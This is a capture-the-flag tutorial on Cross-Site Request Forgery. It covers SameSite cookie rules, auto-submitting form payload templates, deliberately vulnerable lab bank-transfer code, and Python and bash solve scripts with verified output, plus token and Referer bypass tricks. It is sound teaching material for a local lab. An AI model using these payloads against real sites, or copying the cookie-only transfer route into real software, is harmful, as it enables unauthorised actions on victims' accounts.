# Cross-Site Request Forgery (CSRF)

> **Category:** Web · Client-side · **Difficulty:** Intermediate · **Lab demo:** `solves/s14_csrf.py` (verified ✔, real Chrome bot)
> **Related:** [10 XSS](../../challenge-types/cross-site-scripting/README.md) · [34 CORS](../../challenge-types/cors-misconfiguration/README.md) · [07 Cookies](../../challenge-types/cookie-and-session-analysis/README.md)
> **Practice first:** exercise W14 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** You make the victim's browser send a **state-changing request** to the target (transfer, change email, make admin). The browser attaches the victim's cookies automatically, so the server treats it as the victim's action. Unlike XSS, you **can't read the response**; you only cause the action.
- **Objective:** Make the admin bot perform an action that benefits you (promote your account, transfer funds, reveal a flag to you).
- **Concepts:** Ambient credentials (cookies), SameSite, same-site vs same-origin, CSRF tokens, Origin/Referer checks.
- **Why organisers use it:** It tests precise understanding of browser cookie rules, which changed significantly (SameSite=Lax default) and are often misunderstood.
- **Difficulty:** Intermediate.

## Recognition
- **Descriptions:** "The admin will visit any link you send", "Change your email in settings", "Admins can promote users", "Our forms are protected because they're POST".
- **Signals:** State-changing endpoints authenticated by cookie only; **no CSRF token** in forms; no `Origin`/`Referer` check; actions possible via GET; a bot that visits *arbitrary* URLs (not only the target's).
- **Different from XSS:** you don't need script execution on the target. Your own page sends the request.

## Prerequisites
- **Essential**
  - A browser attaches cookies to requests to a site **regardless of which page triggered them**, subject to **SameSite**:
    - `SameSite=Strict`: only same-site requests.
    - `SameSite=Lax` (**Chrome default when unset**): same-site requests **plus top-level GET navigations** from other sites. Cross-site POSTs carry no cookie.
    - `SameSite=None; Secure`: always sent (HTTPS only).
  - **Same-site ≠ same-origin.** *Site* = scheme + registrable domain (`example.com`); ports and subdomains don't matter for SameSite. `localhost:5001` and `localhost:5000` are **different origins but the same site**, as are `evil.example.com` and `app.example.com`.
- **Helpful:** CSRF tokens (must be unpredictable, tied to the session, and checked); `Origin`/`Referer` validation and their bypasses (missing Referer allowed, substring checks); JSON CSRF (`text/plain` form trick, or methods that need CORS preflight).
- **Advanced:** Login CSRF, CSRF via file upload, chaining with open redirects, CSRF in WebSocket handshakes ([36](../../challenge-types/websocket-vulnerabilities/README.md)).

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp → Engagement tools → Generate CSRF PoC | Builds an auto-submit HTML form from a request | Pro only; in Community, write the form by hand (template in G) |
| Your web host | Serve the PoC page | python `http.server`, ngrok, GitHub Pages, the lab attacker box |
| DevTools → Application → Cookies | Check SameSite/Secure of the session cookie | decides which attack works |

### Scripts and automation
**PoC templates** (replace the URL and fields):
```html
<!-- POST: auto-submit -->
<form id=f action="https://target/bank/transfer" method=POST>
  <input name=to value=attacker><input name=amount value=1000>
</form><script>f.submit()</script>

<!-- GET state change (works cross-site under Lax: top-level navigation) -->
<script>location = "https://target/account/promote?user=attacker"</script>

<!-- JSON body without preflight: text/plain form trick -->
<form action="https://target/api/settings" method=POST enctype=text/plain>
  <input name='{"role":"admin","x":"' value='"}'>
</form><script>document.forms[0].submit()</script>
```
The lab helper `host_page(name, html)` in `solves/common.py` uploads a PoC to the attacker box and returns its URL.

## Solving workflow
1. **Find a valuable state-changing request** (promote, transfer, change email/password, add API key). Capture it in Burp.
2. **List what authenticates it:** cookie only? Header token? CSRF token in the body?
3. **Test token enforcement:** remove the token, empty it, use a token from another session, change the method (POST→GET). Any of these working means CSRF is possible.
4. **Check the cookie's SameSite attribute** and work out where your page will be hosted relative to the target:
   - Same site (sibling subdomain, another port on the same host, uploaded HTML on the target) → any method works.
   - Cross-site with Lax → you need a **GET** that changes state (top-level navigation).
   - `None` → anything works.
5. **Check `Origin`/`Referer` validation:** send the request with a foreign Origin and with none at all.
6. **Write the PoC:** an auto-submitting form (POST) or `location=` navigation (GET).
7. **Host it, test it in your own logged-in browser, then send it to the bot.** Verify the effect (balance, role) afterwards.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Our bank's admin clicks every link in support tickets. Transfers are POST-only and cookies are SameSite=Lax, so we're safe."* Victim app: `http://localhost:5000`. Your page: `http://localhost:5001`.

**Vulnerable code** (cookie-only auth, no token, no Origin check):
<!-- BEGIN lab-source routes/client.py:transfer -->
_Vulnerable code: `challenges/web/scripts/lab/routes/client.py`_

```python
@bp.post("/bank/transfer")
def transfer():
    if request.cookies.get("lab_admin") != "1":
        return {"error": "login required"}, 401
    to = request.form.get("to", "")
    amount = int(request.form.get("amount", "0"))
    if to in BALANCES and 0 < amount <= BALANCES["admin"]:
        BALANCES["admin"] -= amount
        BALANCES[to] += amount
        return {"ok": True}
    return {"ok": False}, 400
```
<!-- END lab-source routes/client.py:transfer -->

**Solve script:**
<!-- BEGIN demo-code s14 -->
_File: `challenges/web/scripts/lab/solves/s14_csrf.py`_

```python
"""14 CSRF: auto-submitting form hosted on the attacker's page.

Attacker page origin: http://localhost:5001  Victim: http://localhost:5000
Different ORIGIN (port differs) but the same SITE (localhost), so SameSite=Lax
cookies are still attached to the cross-origin POST.
"""
import requests
from common import BASE, step, show, admin_bot, host_page, find_flag, done

step("Transfer endpoint: POST form, cookie auth, no CSRF token, no Origin check")
r = requests.post(f"{BASE}/bank/transfer", data={"to": "attacker", "amount": "1000"})
show("unauthenticated attempt", f"{r.status_code} {r.text}")

html = f"""<html><body>
<form id="f" action="{BASE}/bank/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="1000">
</form>
<script>document.getElementById('f').submit()</script>
</body></html>"""
url = host_page("csrf.html", html)
show("attacker page", url)

show("balance before", requests.get(f"{BASE}/bank/balance", params={"user": "attacker"}).json())
show("bot", admin_bot("14", url))
r = requests.get(f"{BASE}/bank/balance", params={"user": "attacker"})
show("balance after", r.json())
done(find_flag(r.text))
```
<!-- END demo-code s14 -->

**Actual output:**
<!-- BEGIN demo-output s14 -->
```text
$ python3 solves/s14_csrf.py
[*] Transfer endpoint: POST form, cookie auth, no CSRF token, no Origin check
    unauthenticated attempt: 401 {"error":"login required"}
    attacker page: http://localhost:5001/page/csrf.html
    balance before: {'balance': 0, 'user': 'attacker'}
    bot: {'bot': 'visited'}
    balance after: {'balance': 1000, 'flag': 'FLAG{same_site_is_not_same_origin}', 'user': 'attacker'}
[+] FLAG: FLAG{same_site_is_not_same_origin}
```
<!-- END demo-output s14 -->

**Interpretation:** The bot loaded our page on `localhost:5001`, which auto-submitted a POST form to `localhost:5000/bank/transfer`. Even though the cookie is `SameSite=Lax` and this is a cross-**origin** POST, the request is **same-site** (both `localhost`), so Chrome attached the admin cookie. Balance went 0 → 1000 and the flag appeared.

**Why it works:** SameSite is about *sites*, not *origins*. In real deployments, any page on any subdomain (user content, a forgotten marketing site, an XSS on a sibling app) counts as same-site. Only a CSRF token or an Origin check would have stopped this.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s14 -->
_File: `challenges/web/scripts/lab/solves/s14_csrf.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 14 CSRF from a Kali terminal: write an auto-submitting form, host it on our (same-site) server, send it to the bot.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; A=http://localhost:5001
cat > /tmp/wk/csrf.html <<HTML
<html><body><form id="f" action="$T/bank/transfer" method="POST">
<input name="to" value="attacker"><input name="amount" value="1000"></form>
<script>document.getElementById('f').submit()</script></body></html>
HTML
url=$(curl -s -X POST --data-binary @/tmp/wk/csrf.html $A/page/csrf.html | jq -r .url); echo "[*] hosted at $url"
curl -s -G $T/bot/visit --data-urlencode demo=14 --data-urlencode "url=$url" | jq -c .
curl -s -G $T/bank/balance --data-urlencode user=attacker | tee /tmp/wk/w14; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w14 | head -1)"
```
<!-- END demo-kali s14 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s14 -->
```text
$ bash solves/s14_csrf.sh
[*] hosted at http://localhost:5001/page/csrf.html
{"bot":"visited"}
{"balance":2000,"flag":"FLAG{same_site_is_not_same_origin}","user":"attacker"}

[+] FLAG: FLAG{same_site_is_not_same_origin}
```
<!-- END demo-kali-output s14 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Assuming any CSRF works cross-site in 2026:** Lax-by-default blocks cross-site POST cookies. Check the attribute and your hosting site.
- **Hosting on an unrelated domain when the bot only visits the target's URLs:** then you need an open redirect or an upload on the target.
- **JSON endpoints:** `application/json` triggers a CORS preflight. Try whether the server accepts `text/plain` or form-encoded bodies.
- **Bot timing:** the auto-submit must happen immediately on load; bots close pages after a few seconds.
- **Dead end:** unpredictable per-session token that's validated, plus Strict cookies. Look for XSS on the target instead (which defeats CSRF protections).

### Advanced techniques and variations
- **Token bypasses:** token not tied to the session (use yours); token only checked when present (delete it); token in a cookie matched against a body value (double-submit) that you can set via cookie injection.
- **Referer bypasses:** `<meta name="referrer" content="no-referrer">` when a missing Referer is allowed; `https://target.com.evil.com/` for substring checks.
- **Lax+POST two-minute window:** Chrome sends Lax-by-default cookies on cross-site POST for 2 minutes after the cookie is *set* (if no explicit SameSite). Force a fresh login, then POST.
- **Method override:** `POST /x?_method=DELETE`, or GET routes that share handlers with POST.

## Quick reference
| | |
|---|---|
| **Recognise** | bot visits arbitrary URLs; cookie-only auth on state changes; no CSRF token |
| **First 3 actions** | capture the action · strip/alter token & method · read SameSite and work out same-site vs cross-site |
| **Tools** | Burp, hosted PoC page, DevTools Application |
| **Key payloads** | auto-submit form · `location=` GET · `enctype=text/plain` JSON trick |
| **Next steps** | need to read responses → XSS/CORS ([10](../../challenge-types/cross-site-scripting/README.md), [34](../../challenge-types/cors-misconfiguration/README.md)) |
| **Pitfalls** | site vs origin, Lax default, JSON preflight, bot timing |
